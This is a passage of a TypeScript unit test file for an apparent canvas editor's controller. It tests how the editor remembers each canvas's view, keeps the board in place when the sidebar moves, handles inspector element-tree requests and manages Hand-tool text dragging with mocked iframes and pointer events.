        expect(painted(h)).toEqual([]);
        expect(copied(h)).toBeNull();
      } finally { h.controller.dispose(); }
    });

    // A range waiting for its cursor reading counts as the person's drag for Esc.
    it("Esc while the cursor reply is on its way clears the waiting range and keeps the element selection", async () => {
      const h = harness();
      try {
        h.select(1);
        post(h);
        expect(press(h, "Escape").defaultPrevented).toBe(true);
        expect(clears(h)).toHaveLength(1);
        expect(posted(h).some(m => m.type === "select-parent")).toBe(false);
        await flush();
        expect(painted(h)).toEqual([]);
        expect(copied(h)).toBeNull();
        expect(h.state().selection).not.toBeNull();
      } finally { h.controller.dispose(); }
    });
  });
});

// PRODUCT §5 'Canvas view': while the app runs, each canvas reopens where the person left it.
describe("per-canvas view memory", () => {
  const settled = (h: ReturnType<typeof selectionHarness>, href: string) => { h.layout({ href }); h.controller.settleFit(); };
  const pan = (h: ReturnType<typeof selectionHarness>, dx: number, dy: number) => h.controller.wheel({ dx, dy, ctrl: false, meta: false, deltaMode: 0 }, { x: 400, y: 300 });
  const fit = fitWidth(600, { width: 800, height: 600 }, FIT_INSET);
  // A on screen, panned, then left for B and laid out there.
  function leftA() {
    const h = selectionHarness();
    h.controller.settleFit();
    pan(h, 20, 10);
    const view = h.controller.currentView();
    h.controller.openCanvas("/repo", h.other);
    settled(h, h.other.url);
    return { h, view };
  }

  it("reopens a canvas of the same worktree where it was left, by any plain open such as Back or Quick Open", () => {
    const { h, view } = leftA();
    try {
      const otherView = h.controller.currentView();
      h.controller.openCanvas("/repo", h.row);
      expect(h.controller.currentView()).toEqual(view);
      h.layout();
      h.controller.settleFit();
      expect(h.controller.currentView()).toEqual(view);
      h.controller.openCanvas("/repo", h.other);
      expect(h.controller.currentView()).toEqual(otherView);
    } finally { h.controller.dispose(); }
  });

  it("reopens it where it was left after the Overview", () => {
    const h = selectionHarness();
    try {
      h.controller.settleFit();
      pan(h, 20, 10);
      const view = h.controller.currentView();
      h.controller.showOverview();
      h.controller.openCanvas("/repo", h.row);
      expect(h.controller.currentView()).toEqual(view);
    } finally { h.controller.dispose(); }
  });

  it("a canvas left under the Overview before its first Fit settled opens at the fit again", () => {
    const h = selectionHarness();
    try {
      h.controller.settleFit();
      h.controller.openCanvas("/repo", h.other);
      h.layout({ href: h.other.url });
      h.controller.showOverview();
      h.viewport.clientWidth = 500;
      h.controller.openCanvas("/repo", h.other);
      h.controller.settleFit();
      expect(h.controller.currentView()).toEqual(fitWidth(600, { width: 500, height: 600 }, FIT_INSET));
    } finally { h.controller.dispose(); }
  });

  it("leaving a canvas without a board width records nothing over another canvas", () => {
    const h = selectionHarness();
    try {
      const { width: _width, ...noWidth } = { ...h.other, path: ".doan/canvases/c.html", id: "c", url: "http://localhost/t/k/f/.doan/canvases/c.html" };
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [h.row, h.other, noWidth] }]);
      h.controller.settleFit();
      pan(h, 20, 10);
      const view = h.controller.currentView();
      h.controller.openCanvas("/repo", noWidth);
      expect(h.state().status).toBe("noWidth");
      h.controller.openCanvas("/repo", h.other);
      settled(h, h.other.url);
      h.controller.openCanvas("/repo", noWidth);
      h.controller.openCanvas("/repo", h.row);
      expect(h.controller.currentView()).toEqual(view);
    } finally { h.controller.dispose(); }
  });

  it("keeps the same path in another worktree apart", () => {
    const h = selectionHarness();
    try {
      const copy = { ...h.row, url: "http://localhost/t/k/g/.doan/canvases/a.html" };
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [h.row, h.other] }, { path: "/wt", kind: "list", servedRev: 0, canvases: [copy] }]);
      h.controller.settleFit();
      pan(h, 20, 10);
      const here = h.controller.currentView();
      h.controller.openCanvas("/wt", copy);
      expect(h.controller.currentView()).toEqual(fit);
      settled(h, copy.url);
      pan(h, -30, 40);
      const there = h.controller.currentView();
      h.controller.openCanvas("/repo", h.row);
      expect(h.controller.currentView()).toEqual(here);
      h.controller.openWorkspace("/wt", () => {});
      expect(h.controller.currentView()).toEqual(there);
    } finally { h.controller.dispose(); }
  });

  it("a frame target wins over the memory", () => {
    const { h, view } = leftA();
    try {
      h.controller.openCanvas("/repo", h.row, { frame: "hero" });
      expect(h.controller.currentView()).toEqual(fit);
      h.layout();
      expect(h.state().currentFrame).toBe(1);
      expect(h.controller.currentView()).not.toEqual(view);
    } finally { h.controller.dispose(); }
  });

  it("opens at the fit when no frame overlaps the remembered view any more, once", () => {
    const { h, view } = leftA();
    try {
      h.controller.openCanvas("/repo", h.row);
      // The first layout of a hidden iframe is not measured yet.
      h.layout({ viewport: 0, frames: [{ id: "far", x: 5000, y: 5000, width: 10, height: 10 }] });
      expect(h.controller.currentView()).toEqual(view);
      h.layout({ frames: [{ id: "far", x: 5000, y: 5000, width: 10, height: 10 }] });
      expect(h.controller.currentView()).toEqual(fit);
      pan(h, 9000, 9000);
      const empty = h.controller.currentView();
      h.layout({ frames: [{ id: "far", x: 5000, y: 5000, width: 10, height: 10 }] });
      expect(h.controller.currentView()).toEqual(empty);
    } finally { h.controller.dispose(); }
  });

  it("keeps the board's screen position across a sidebar fold made while another canvas was shown", () => {
    let resized: (() => void) | null = null;
    vi.stubGlobal("ResizeObserver", class { constructor(callback: () => void) { resized = callback; } observe() {} disconnect() {} });
    const h = selectionHarness();
    const edge = { left: 240 };
    h.viewport.getBoundingClientRect = () => ({ left: edge.left, top: 0, right: edge.left + 800, bottom: 600, x: edge.left, y: 0, width: 800, height: 600 }) as DOMRect;
    const resize = (left: number) => { edge.left = left; (resized as (() => void) | null)?.(); };
    try {
      resize(240);
      h.controller.settleFit();
      pan(h, 20, 10);
      const screenX = edge.left + h.controller.currentView().x;
      h.controller.openCanvas("/repo", h.other);
      settled(h, h.other.url);
      resize(0);
      h.controller.openCanvas("/repo", h.row);
      expect(edge.left + h.controller.currentView().x).toBe(screenX);
    } finally { h.controller.dispose(); }
  });

  it("an open canvas that moves takes its memory to the new path", () => {
    const { h, view } = leftA();
    try {
      h.controller.openCanvas("/repo", h.row);
      settled(h, h.row.url);
      const moved = { ...h.row, path: ".doan/canvases/moved.html", url: "http://localhost/t/k/f/.doan/canvases/moved.html" };
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [moved, h.other] }]);
      expect(h.state().open.canvas).toBe(moved.path);
      // Left before the moved document lays out, so only the moved memory can bring the view back.
      h.controller.openCanvas("/repo", h.other);
      h.controller.openCanvas("/repo", moved);
      expect(h.controller.currentView()).toEqual(view);
    } finally { h.controller.dispose(); }
  });

  it("another canvas id at the open path forgets the memory there", () => {
    const { h } = leftA();
    try {
      h.controller.openCanvas("/repo", h.row);
      settled(h, h.row.url);
      const replaced = { ...h.row, id: "a2" };
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [replaced, h.other] }]);
      h.controller.openCanvas("/repo", h.other);
      h.controller.openCanvas("/repo", replaced);
      expect(h.controller.currentView()).toEqual(fit);
    } finally { h.controller.dispose(); }
  });

  it("forgets a canvas that left the list", () => {
    const { h } = leftA();
    try {
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [h.other] }]);
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 2, canvases: [h.row, h.other] }]);
      h.controller.openCanvas("/repo", h.row);
      expect(h.controller.currentView()).toEqual(fit);
    } finally { h.controller.dispose(); }
  });

  it("zoom, pan and wheel write no memory", () => {
    const h = selectionHarness();
    const record = vi.spyOn(CanvasController.prototype as unknown as { recordView(): void }, "recordView");
    try {
      h.controller.settleFit();
      pan(h, 20, 10);
      h.controller.wheel({ dx: 0, dy: -3, ctrl: true, meta: false, deltaMode: 0 }, { x: 400, y: 300 });
      h.controller.zoomTo(1.5);
      h.controller.command("zoomIn");
      h.nextFrame();
      expect(record).not.toHaveBeenCalled();
    } finally { record.mockRestore(); h.controller.dispose(); }
  });
});

// Like the conversation panel on the right edge, a moving left sidebar leaves the board where it is on screen.
describe("canvas area's left edge moves", () => {
  function shell(left: number, width: number) {
    const host = Object.assign(new EventTarget(), { getSelection: (): Selection | null => null });
    vi.stubGlobal("window", host);
    const frame = Object.assign(new EventTarget(), { contentWindow: { postMessage: vi.fn() }, style: {}, setAttribute: vi.fn(), remove: vi.fn(), replaceWith: vi.fn() });
    vi.stubGlobal("document", { createElement: () => frame });
    let resized: (() => void) | null = null;
    vi.stubGlobal("ResizeObserver", class { constructor(callback: () => void) { resized = callback; } observe() {} disconnect() {} });
    const edge = { left, width };
    const viewport = Object.assign(new EventTarget(), {
      nodeType: 1, clientWidth: width, clientHeight: 600, focus: vi.fn(),
      // A plain rect: the test environment has no DOMRect.
      getBoundingClientRect: () => { const height = edge.width === 0 ? 0 : 600; return { x: edge.left, y: 48, left: edge.left, top: 48, right: edge.left + edge.width, bottom: 48 + height, width: edge.width, height, toJSON: () => ({}) }; },
    });
    // Object.assign would copy a getter's value once.
    Object.defineProperty(viewport, "clientWidth", { get: () => edge.width });
    const board = { style: { transform: "", visibility: "" }, hidden: true, prepend: vi.fn() };
    const controller = new CanvasController(viewport, board, { append: vi.fn() }, vi.fn(), vi.fn(), fakeLayer(), async () => null, () => () => {});
    // A ResizeObserver reports every observed element once after observe().
    (resized as (() => void) | null)?.();
    const row = { path: ".doan/canvases/a.html", url: "http://localhost/a.html", width: 1200 };
    controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row] }]);
    controller.openCanvas("/repo", row);
    const screenX = () => edge.left + controller.currentView().x;
    const resize = (to: { left?: number; width?: number }) => { Object.assign(edge, to); resized?.(); };
    return { controller, screenX, resize };
  }

  it("keeps the board's screen position when the sidebar folds and unfolds", () => {
    const h = shell(248, 800);
    try {
      h.controller.settleFit();
      const before = h.screenX();
      h.resize({ left: 8, width: 1040 });
      expect(h.screenX()).toBe(before);
      h.resize({ left: 248, width: 800 });
      expect(h.screenX()).toBe(before);
    } finally { h.controller.dispose(); }
  });

  it("holds on every step of the fold animation and a width drag", () => {
    const h = shell(248, 800);
    try {
      h.controller.settleFit();
      const before = h.screenX();
      for (const left of [230.5, 180.25, 96, 20.75, 8, 120, 300, 248]) {
        h.resize({ left, width: 1048 - left });
        expect(h.screenX()).toBeCloseTo(before, 6);
      }
    } finally { h.controller.dispose(); }
  });

  it("leaves the view alone when only the right edge moves", () => {
    const h = shell(248, 800);
    try {
      h.controller.settleFit();
      const view = h.controller.currentView();
      h.resize({ width: 1100 });
      expect(h.controller.currentView()).toEqual(view);
    } finally { h.controller.dispose(); }
  });

  it("a first Fit the sidebar moved before it settled still settles to the column", () => {
    const h = shell(248, 800);
    try {
      h.resize({ left: 8, width: 1040 });
      h.controller.settleFit();
      expect(h.controller.currentView()).toEqual(fitWidth(1200, { width: 1040, height: 600 }, FIT_INSET));
    } finally { h.controller.dispose(); }
  });

  it("ignores the area while it is not laid out, and counts the edge it had when it comes back", () => {
    const h = shell(248, 800);
    try {
      h.controller.settleFit();
      const before = h.screenX();
      h.resize({ left: 0, width: 0 });
      h.resize({ left: 8, width: 1040 });
      expect(h.screenX()).toBe(before);
    } finally { h.controller.dispose(); }
  });
});

describe("the inspector's element tree", () => {
  const harness = () => { const h = selectionHarness(); h.layout({ document: "doc" }); return h; };
  const posted = (h: ReturnType<typeof harness>) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);
  const answer = (over: Record<string, unknown> = {}) => ({ type: "element-tree", document: "doc", seq: 1, truncated: false,
    nodes: [{ depth: 0, name: "Hero", kind: "frame", anchor: { selector: "section", frame: "hero" }, rect: { x: 0, y: 20, width: 10, height: 10 } }], ...over });

  it("a request goes to the last laid-out document on its own seq, apart from the selection's", () => {
    const h = harness();
    try {
      expect(h.controller.requestElementTree()).toBe(true);
      expect(h.controller.requestElementTree()).toBe(true);
      expect(posted(h).filter(message => message.type === "element-tree")).toEqual([{ type: "element-tree", document: "doc", seq: 1 }, { type: "element-tree", document: "doc", seq: 2 }]);
      h.controller.selectElement({ selector: "#cta", doanId: "cta" });
      expect(posted(h).at(-1)).toEqual({ type: "select-anchor", selector: "#cta", doanId: "cta", seq: 1 });
    } finally { h.controller.dispose(); }
  });

  it("refuses an app-control tree with nothing selected instead of answering an empty tree", async () => {
    const h = harness();
    try {
      await expect(h.controller.controlTree({ root: "/repo", path: h.row.path, document: "doc" })).resolves.toEqual({ outcome: "no_selection" });
      expect(posted(h).some(message => message.type === "element-tree")).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("returns a bound app-control tree without replacing the inspector's listener", async () => {
    const h = harness(), listener = vi.fn();
    h.controller.selectElement({ selector: "#cta", doanId: "cta" }); h.select(1);
    h.controller.onElementTree(listener);
    const result = h.controller.controlTree({ root: "/repo", path: h.row.path, document: "doc" });
    h.receive(answer());
    await expect(result).resolves.toMatchObject({ outcome: "read", nodes: [{ name: "Hero" }] });
    expect(listener).toHaveBeenCalledTimes(1);
    const stale = h.controller.controlTree({ root: "/repo", path: h.row.path, document: "doc" });
    h.layout({ document: "doc2" }); await expect(stale).resolves.toMatchObject({ outcome: "changed" });
    h.controller.dispose();
  });

  it("nothing is asked before a canvas has laid out", () => {
    const h = selectionHarness();
    try {
      h.controller.openCanvas("/repo", h.other);
      expect(h.controller.requestElementTree()).toBe(false);
      expect(posted(h).some(message => message.type === "element-tree")).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("only the answer to the latest request, from the document it went to, reaches the listener; it changes no selection", () => {
    const h = harness();
    try {
      const listener = vi.fn();
      h.controller.onElementTree(listener);
      h.controller.requestElementTree();
      h.controller.requestElementTree();
      h.receive(answer({ seq: 1 }));
      h.receive(answer({ seq: 2, document: "other" }));
      expect(listener).not.toHaveBeenCalled();
      h.receive(answer({ seq: 2 }));
      expect(listener).toHaveBeenCalledTimes(1);
      expect(listener.mock.calls[0]![0]).toMatchObject({ seq: 2, document: "doc" });
      expect(h.state()?.selection ?? null).toBeNull();
      // A new document: the earlier request's answer no longer counts.
      h.controller.requestElementTree();
      h.layout({ document: "doc2" });
      h.receive(answer({ seq: 3 }));
      expect(listener).toHaveBeenCalledTimes(1);
    } finally { h.controller.dispose(); }
  });

  it("a menu row's node is marked where the hover mark goes, and taken off again", () => {
    const h = harness();
    try {
      h.controller.previewElement({ x: 0, y: 20, width: 10, height: 10 });
      const mark = h.markOf("hover")!;
      expect(mark.hidden).toBe(false);
      const shown = { ...mark.style };
      h.controller.previewElement(null);
      expect(mark.hidden).toBe(true);
      // The canvas's own hover is still the hover mark once the menu's is gone.
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 20, width: 10, height: 10 } });
      expect(mark.hidden).toBe(false);
      expect(mark.style).toEqual(shown);
    } finally { h.controller.dispose(); }
  });

  it("picking a row selects that node by select-anchor, as the canvas answers it, without taking focus as a click would", () => {
    const h = harness();
    try {
      h.controller.selectElement({ selector: '[data-doan-id="cta"]', doanId: "cta" });
      expect(posted(h).at(-1)).toEqual({ type: "select-anchor", selector: '[data-doan-id="cta"]', doanId: "cta", seq: 1 });
      h.select(1, { answer: "select-anchor" });
      expect(h.state()?.selection).toMatchObject({ element: { doanId: "cta" } });
      expect(h.viewport.focus).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });
});

// The drag layer takes every press and pans only when text-hit says the press is not on text.
describe("hand text drag", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  type H = ReturnType<typeof selectionHarness>;
  const RECT = { x: 10, y: 20, width: 50, height: 18 };
  const harness = () => { const h = selectionHarness(); h.layout({ document: "doc" }); return h; };
  const flush = async () => { for (let i = 0; i < 6; i++) await Promise.resolve(); };
  const posted = (h: H) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);
  const ofType = (h: H, type: string) => posted(h).filter(m => m.type === type);
  const translate = (h: H) => /translate\((-?[\d.]+)px, (-?[\d.]+)px\)/.exec(h.board.style.transform)!.slice(1).map(Number);
  const pointer = (h: H, type: string, over: Record<string, unknown> = {}) => {
    const event = Object.assign(new Event(type, { cancelable: true }), { button: 0, buttons: 1, pointerId: 1, clientX: 0, clientY: 0, ...over });
    h.layer.dispatchEvent(event);
    return event;
  };
  const key = (h: H, type: "keydown" | "keyup", code: string) => {
    const keyName = code === "Space" ? " " : code === "Escape" ? "Escape" : code.slice(3).toLowerCase();
    const event = Object.assign(new Event(type, { cancelable: true }), { code, key: keyName });
    h.host.dispatchEvent(event);
    return event;
  };
  const hand = (h: H) => { h.controller.setTool("hand"); };
  const lastProbe = (h: H, type: string) => ofType(h, type).at(-1)?.probe as number;
  const hit = (h: H, probe: number, value: boolean, document = "doc") => h.receive({ type: "text-hit", document, probe, hit: value });
  const range = async (h: H, over: Record<string, unknown> = {}) => { h.receive({ type: "text-range", document: "doc", epoch: 0, dragging: false, rects: [RECT], text: "Copy me", ...over }); await flush(); };
  const painted = (h: H) => {
    const layer = h.markOf("text-range");
    return layer === undefined || layer.hidden ? [] : layer.children.filter(child => !child.hidden);
  };
  const copied = (h: H) => {
    const setData = vi.fn();
    h.host.dispatchEvent(Object.assign(new Event("copy", { bubbles: true, cancelable: true }), { clipboardData: { setData } }));
    return setData.mock.calls.at(-1)?.[1] ?? null;
  };
  const boardPoint = (h: H, x: number, y: number) => screenToBoard(h.controller.currentView(), { x, y });

  it("a plain press asks the canvas at the board point and pans only once it answers off text, with the travel so far", () => {
    const h = harness();
    try {
      hand(h);
      const [x0, y0] = translate(h);
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      const at = boardPoint(h, 100, 100);
      expect(ofType(h, "text-press")).toEqual([{ type: "text-press", epoch: expect.any(Number), x: at.x, y: at.y, sx: 100, sy: 100, probe: expect.any(Number) }]);
      expect(h.layer.captured.has(1)).toBe(true);
      pointer(h, "pointermove", { clientX: 130, clientY: 90 });
      expect(translate(h)).toEqual([x0, y0]);
      hit(h, lastProbe(h, "text-press"), false);
      expect(translate(h)).toEqual([x0! + 30, y0! - 10]);
      expect("grabbing" in h.layer.dataset).toBe(true);
      pointer(h, "pointermove", { clientX: 135, clientY: 95 });
      expect(translate(h)).toEqual([x0! + 35, y0! - 5]);
      pointer(h, "pointerup", { clientX: 135, clientY: 95 });
      expect(ofType(h, "text-move")).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  it("a press on text drives the canvas's drag: moves become text-move, the release text-release, and the board stays", () => {
    const h = harness();
    try {
      hand(h);
      const before = translate(h);
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      pointer(h, "pointermove", { clientX: 102, clientY: 100 });
      const epoch = ofType(h, "text-press")[0]!.epoch;
      hit(h, lastProbe(h, "text-press"), true);
      // The travel before the answer goes to the canvas, whose own 4 px decide when the press becomes a drag.
      expect(ofType(h, "text-move").at(-1)).toEqual({ type: "text-move", epoch, ...boardPoint(h, 102, 100), sx: 102, sy: 100 });
      pointer(h, "pointermove", { clientX: 160, clientY: 100 });
      expect(ofType(h, "text-move").at(-1)).toEqual({ type: "text-move", epoch, ...boardPoint(h, 160, 100), sx: 160, sy: 100 });
      expect("grabbing" in h.layer.dataset).toBe(false);
      expect("text" in h.layer.dataset).toBe(true);
      pointer(h, "pointerup", { clientX: 160, clientY: 100 });
      expect(ofType(h, "text-release").at(-1)).toEqual({ type: "text-release", epoch, ...boardPoint(h, 160, 100) });
      expect(translate(h)).toEqual(before);
      expect(h.layer.captured.has(1)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  // With another button still held, letting go of the primary one comes as a move, not a pointerup.
  it("a move that lets go of the primary button while another stays held ends the text drag and the pan there", () => {
    const h = harness();
    try {
      hand(h);
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      hit(h, lastProbe(h, "text-press"), true);
      pointer(h, "pointermove", { clientX: 160, clientY: 100, buttons: 3 });
      const epoch = ofType(h, "text-press")[0]!.epoch;
      const moves = ofType(h, "text-move").length;
      pointer(h, "pointermove", { clientX: 170, clientY: 100, buttons: 2 });
      expect(ofType(h, "text-release").at(-1)).toEqual({ type: "text-release", epoch, ...boardPoint(h, 170, 100) });
      expect(ofType(h, "text-move")).toHaveLength(moves);
      expect(h.layer.captured.has(1)).toBe(false);
      pointer(h, "pointermove", { clientX: 220, clientY: 100, buttons: 2 });
      expect(ofType(h, "text-move")).toHaveLength(moves);

      pointer(h, "pointerdown", { clientX: 100, clientY: 300 });
      hit(h, lastProbe(h, "text-press"), false);
      pointer(h, "pointermove", { clientX: 120, clientY: 300, buttons: 3 });
      const panned = translate(h);
      pointer(h, "pointermove", { clientX: 160, clientY: 300, buttons: 2 });
      expect(translate(h)).toEqual(panned);
      expect("grabbing" in h.layer.dataset).toBe(false);
      expect(h.layer.captured.has(1)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  // The board menu waits for no drag: a right press over a Space drag opens nothing and the primary release still ends it.
  it("a right press during a Space drag over a selection opens no board menu, and the primary-up move still ends the drag", async () => {
    const h = harness();
    const menu = { open: vi.fn(), close: vi.fn() };
    h.controller.boardMenu = menu;
    try {
      h.select(1);
      key(h, "keydown", "Space");
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      pointer(h, "pointermove", { clientX: 120, clientY: 100, buttons: 3 });
      h.viewport.dispatchEvent(new Event("contextmenu", { cancelable: true }));
      h.receive({ type: "context", seq: 1 });
      await flush();
      expect(menu.open).not.toHaveBeenCalled();
      const panned = translate(h);
      pointer(h, "pointermove", { clientX: 160, clientY: 100, buttons: 2 });
      expect(translate(h)).toEqual(panned);
      expect(h.layer.captured.has(1)).toBe(false);
      expect(h.state().selection).not.toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("a cancelled or lost pointer releases the canvas's drag with no point", () => {
    for (const end of ["pointercancel", "lostpointercapture"]) {
      const h = harness();
      try {
        hand(h);
        pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
        hit(h, lastProbe(h, "text-press"), true);
        pointer(h, end, { clientX: 160, clientY: 100 });
        expect([end, ofType(h, "text-release").at(-1)]).toEqual([end, { type: "text-release", epoch: expect.any(Number) }]);
      } finally { h.controller.dispose(); }
    }
  });

  it("a release before the answer still releases the canvas's press; a late answer then does nothing", () => {
    const h = harness();
    try {
      hand(h);
      const before = translate(h);
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      pointer(h, "pointerup", { clientX: 100, clientY: 100 });
      expect(ofType(h, "text-release")).toHaveLength(1);
      hit(h, lastProbe(h, "text-press"), false);
      hit(h, lastProbe(h, "text-press"), true);
      pointer(h, "pointermove", { clientX: 160, clientY: 100 });
      expect(translate(h)).toEqual(before);
      expect(ofType(h, "text-move")).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  it("an answer for another probe or another document is not the press's", () => {
    const h = harness();
    try {
      hand(h);
      const before = translate(h);
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      pointer(h, "pointermove", { clientX: 130, clientY: 100 });
      const probe = lastProbe(h, "text-press");
      hit(h, probe + 1, false);
      hit(h, probe, false, "other");
      expect(translate(h)).toEqual(before);
      hit(h, probe, false);
      expect(translate(h)[0]).toBe(before[0]! + 30);
    } finally { h.controller.dispose(); }
  });

  it("a press with ⌘, ⌥, ⇧ or Ctrl, or with Space held, pans at once without asking", () => {
    for (const over of [{ metaKey: true }, { altKey: true }, { shiftKey: true }, { ctrlKey: true }]) {
      const h = harness();
      try {
        hand(h);
        const [x0] = translate(h);
        pointer(h, "pointerdown", { clientX: 100, clientY: 100, ...over });
        pointer(h, "pointermove", { clientX: 130, clientY: 100, ...over });
        expect([over, ofType(h, "text-press"), translate(h)[0]]).toEqual([over, [], x0! + 30]);
      } finally { h.controller.dispose(); }
    }
    const h = harness();
    try {
      key(h, "keydown", "Space");
      const [x0] = translate(h);
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      pointer(h, "pointermove", { clientX: 130, clientY: 100 });
      expect([ofType(h, "text-press"), translate(h)[0]]).toEqual([[], x0! + 30]);
    } finally { h.controller.dispose(); }
  });

  it("a range made in Hand is painted and copied", async () => {
    const h = harness();
    try {
      hand(h);
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      hit(h, lastProbe(h, "text-press"), true);
      pointer(h, "pointermove", { clientX: 160, clientY: 100 });
      await range(h, { dragging: true, text: undefined });
      expect(painted(h)).toHaveLength(1);
      pointer(h, "pointerup", { clientX: 160, clientY: 100 });
      await range(h);
      expect(painted(h)).toHaveLength(1);
      expect(copied(h)).toBe("Copy me");
    } finally { h.controller.dispose(); }
  });

  // ⌘Tab mid-drag: the window's blur ends the drag, and the lost capture that follows finds no drag to release.
  it("the app losing focus mid-drag releases the canvas's drag, so the keys and the wheel work after coming back", async () => {
    const h = harness();
    try {
      hand(h);
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      hit(h, lastProbe(h, "text-press"), true);
      pointer(h, "pointermove", { clientX: 160, clientY: 100 });
      await range(h, { dragging: true, text: undefined });
      (h.doc as { hasFocus: () => boolean }).hasFocus = () => false;
      h.host.dispatchEvent(new Event("blur"));
      pointer(h, "lostpointercapture");
      expect(ofType(h, "text-release")).toEqual([{ type: "text-release", epoch: expect.any(Number) }]);
      // The canvas answers the release with the range it ended on.
      await range(h);
      expect(painted(h)).toHaveLength(1);
      (h.doc as { hasFocus: () => boolean }).hasFocus = () => true;
      h.controller.wheel({ dx: 10, dy: 0, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      expect([...ofType(h, "text-point"), ...ofType(h, "text-edge")]).toEqual([]);
      key(h, "keydown", "KeyV");
      expect(h.state().tool).toBe("select");
    } finally { h.controller.dispose(); }
  });

  it("a range the canvas posts in Hand with no Hand press of its own is not taken", async () => {
    const h = harness();
    try {
      hand(h);
      await range(h);
      expect(painted(h)).toEqual([]);
      expect(copied(h)).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("choosing Hand keeps the range and Select keeps it after; Hand's primary press clears it, a Space or Ctrl press keeps it", async () => {
    const h = harness();
    try {
      await range(h);
      hand(h);
      expect(painted(h)).toHaveLength(1);
      expect(copied(h)).toBe("Copy me");
      expect(ofType(h, "clear-text")).toEqual([]);
      h.controller.setTool("select");
      key(h, "keydown", "KeyH");
      expect(copied(h)).toBe("Copy me");
      key(h, "keydown", "Space");
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      pointer(h, "pointerup", { clientX: 100, clientY: 100 });
      key(h, "keyup", "Space");
      pointer(h, "pointerdown", { clientX: 100, clientY: 100, ctrlKey: true });
      pointer(h, "pointerup", { clientX: 100, clientY: 100, ctrlKey: true });
      expect(copied(h)).toBe("Copy me");
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      expect(painted(h)).toEqual([]);
      expect(copied(h)).toBeNull();
      const clear = ofType(h, "clear-text");
      expect(clear).toEqual([{ type: "clear-text", epoch: 1 }]);
      // The press asks under the epoch it just cleared, so the canvas takes it.
      expect(ofType(h, "text-press").at(-1)).toMatchObject({ epoch: 1 });
    } finally { h.controller.dispose(); }
  });

  it("Esc during a Hand text drag ends it and clears the range, and keeps Hand", async () => {
    const h = harness();
    try {
      hand(h);
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      hit(h, lastProbe(h, "text-press"), true);
      pointer(h, "pointermove", { clientX: 160, clientY: 100 });
      await range(h, { dragging: true, text: undefined });
      key(h, "keydown", "Escape");
      expect(h.state().tool).toBe("hand");
      expect(painted(h)).toEqual([]);
      expect(ofType(h, "clear-text")).toHaveLength(1);
      const before = translate(h);
      const moves = ofType(h, "text-move").length;
      pointer(h, "pointermove", { clientX: 200, clientY: 120 });
      expect(translate(h)).toEqual(before);
      expect(ofType(h, "text-move")).toHaveLength(moves);
      pointer(h, "pointerup", { clientX: 200, clientY: 120 });
      key(h, "keydown", "Escape");
      expect(h.state().tool).toBe("select");
    } finally { h.controller.dispose(); }
  });

  it("over text the layer shows the text cursor: a resting move asks the canvas once a frame and the newest answer counts", () => {
    const h = harness();
    try {
      hand(h);
      pointer(h, "pointermove", { clientX: 100, clientY: 100, buttons: 0 });
      pointer(h, "pointermove", { clientX: 110, clientY: 100, buttons: 0 });
      expect(ofType(h, "text-at")).toEqual([]);
      h.nextFrame();
      expect(ofType(h, "text-at")).toEqual([{ type: "text-at", ...boardPoint(h, 110, 100), probe: expect.any(Number) }]);
      const first = lastProbe(h, "text-at");
      hit(h, first, true);
      expect("text" in h.layer.dataset).toBe(true);
      pointer(h, "pointermove", { clientX: 300, clientY: 300, buttons: 0 });
      h.nextFrame();
      hit(h, lastProbe(h, "text-at"), false);
      hit(h, first, true);
      expect("text" in h.layer.dataset).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("Space, a pan and Select take the text cursor away and send no probe", () => {
    const h = harness();
    try {
      hand(h);
      pointer(h, "pointermove", { clientX: 100, clientY: 100, buttons: 0 });
      h.nextFrame();
      hit(h, lastProbe(h, "text-at"), true);
      key(h, "keydown", "Space");
      expect("text" in h.layer.dataset).toBe(false);
      const probes = ofType(h, "text-at").length;
      pointer(h, "pointermove", { clientX: 110, clientY: 100, buttons: 0 });
      h.nextFrame();
      expect(ofType(h, "text-at")).toHaveLength(probes);
      key(h, "keyup", "Space");
      h.controller.setTool("select");
      key(h, "keydown", "Space");
      pointer(h, "pointermove", { clientX: 120, clientY: 100, buttons: 0 });
      h.nextFrame();
      expect(ofType(h, "text-at")).toHaveLength(probes);
      expect("text" in h.layer.dataset).toBe(false);
    } finally { h.controller.dispose(); }
  });
});

// The board's frame labels: a name over each frame's top-left corner, in the overlay, that selects its frame.
describe("frame labels", () => {
  afterEach(() => { endCanvasDrag(); vi.useRealTimers(); vi.unstubAllGlobals(); });
  type H = ReturnType<typeof selectionHarness>;
  const PLAY = "390x844";
  const CUT = "c".repeat(200);
